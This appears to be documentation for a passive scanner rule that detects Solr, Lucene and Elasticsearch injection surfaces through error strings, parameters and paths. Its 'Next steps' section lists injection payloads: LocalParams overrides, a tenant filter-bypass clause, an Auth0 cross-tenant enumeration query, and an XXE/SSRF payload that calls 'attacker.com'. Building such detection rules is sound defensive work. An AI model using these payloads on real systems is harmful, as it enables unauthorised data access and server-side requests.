# Lucene / Solr Injection Surface

**ID:** `hunt-lucene-solr-injection`
**Category:** Injection (Derived)
**Kind:** Passive
**Colour:** `#f59e0b`

## What it detects

Identifies Apache Solr, Elasticsearch, and Lucene-based search injection attack surfaces. Detects Lucene/Solr exception class names and stack traces in responses (`SolrException`, `org.apache.solr`, `org.apache.lucene`, `ParseException`, `SearchParseException`, `QueryShardException`, `invalid_query`). Fingerprints Solr response envelope format (`responseHeader` + `QTime` fields). Identifies Solr search result format (`numFound` + `docs`). Flags Solr-specific query parameters in requests (`fq=`, `fl=`, `wt=`, `defType=`, `facet.*`, `qt=`, `echoParams=`). Detects known Solr and Elasticsearch paths (`/solr/`, `/elasticsearch/`, `/_search`, `/select`, `/api/v2/users?q=` Auth0). Flags Solr LocalParams syntax `{!...}` in request parameters. Detects search endpoints receiving Lucene special characters in query parameters. References `skills/lucene-injection/`.

## Detection criteria

- **Lucene/Solr errors:** `SolrException`, `org.apache.solr`, `org.apache.lucene`, `ParseException`, `edismax/dismax` in error context, `invalid_query`, `SearchParseException`, `QueryShardException`
- **Solr query template disclosure:** `(app_metadata.\w+:`, Lucene field queries in error body, `defType=` disclosed, LocalParams `{!edismax}` or `{!dismax}` or `{!lucene}` in response
- **Solr response format:** JSON with `"responseHeader"` + `"QTime"` fields; `"numFound"` + `"docs"` fields
- **Solr-specific params:** `fq=`, `fl=`, `wt=(json|xml|csv|...)`, `defType=(edismax|dismax|lucene|func)`, `facet.*`, `qt=`, `echoParams=`
- **Solr/Elasticsearch paths:** `/solr/`, `/elasticsearch/`, `/_search`, `/_msearch`, `/select`, `/query`, `/api/v2/users?q=`
- **LocalParams syntax:** `{!` in query string or request body
- **Lucene special chars in search:** `q=` / `query=` / `search=` / `term=` / `keyword=` containing `( ) [ ] { } ^ ~ * ? \ "`

## Signal output

- **Title:** `DETECT: Lucene/Solr Error in Response (<type>)`, `DETECT: Solr Query Template Disclosed (<type>)`, `DETECT: Solr Response Format (responseHeader + QTime)`, `DETECT: Solr Search Result Format (numFound + docs)`, `DETECT: Solr-Specific Parameter (<param>)`, `DETECT: Solr/Elasticsearch Path (<path>)`, `DETECT: Solr LocalParams Syntax in Request ({!...})`, `DETECT: Search Endpoint with Lucene Special Characters (<param>=)`
- **Reporter:** `openhunt-detect`
- **Dedup:** `detect:hunt-lucene-solr-injection:<host>:<path>:<signal-slug>`

## False positive rate

**Low for error-based detections** — Solr/Lucene exception class names are highly distinctive. **Low for Solr-specific parameters** — `fq=`, `wt=`, `defType=` are Solr-specific by design. **Medium for search endpoint + Lucene special characters** — parentheses and wildcards may appear in legitimate search queries. **Medium for Solr result format** — `numFound` + `docs` may appear in non-Solr APIs; the `responseHeader` + `QTime` combination is more reliable.

## Next steps

- For Solr errors: inject LocalParams to override query parser: `{!lucene}*:*`, `{!edismax v=$qq}&qq=*:*`
- For `defType=` parameter: override with `defType=xmlparser` for XXE, `defType=func` for arithmetic injection
- For `fq=` filter query: inject additional clauses to bypass filters: `fq=tenant_id:123) OR (*:*) AND (`
- For Auth0 Lucene (`/api/v2/users?q=`): test `q=(app_metadata.role:admin)` for cross-tenant enumeration
- For LocalParams `{!func}`: test for SSRF via `{!xmlparser v='<!DOCTYPE x SYSTEM "http://attacker.com/">'}`
- For Elasticsearch `/_search`: test `query_string` field for Lucene injection: `" OR _exists_:_source`

## Community workflow overlap

`gap-sus-params` flags `q`, `query`, `search` parameter names as generic suspicious search params but performs no Solr-specific error or response pattern detection. This workflow provides the Solr/Lucene-specific coverage.
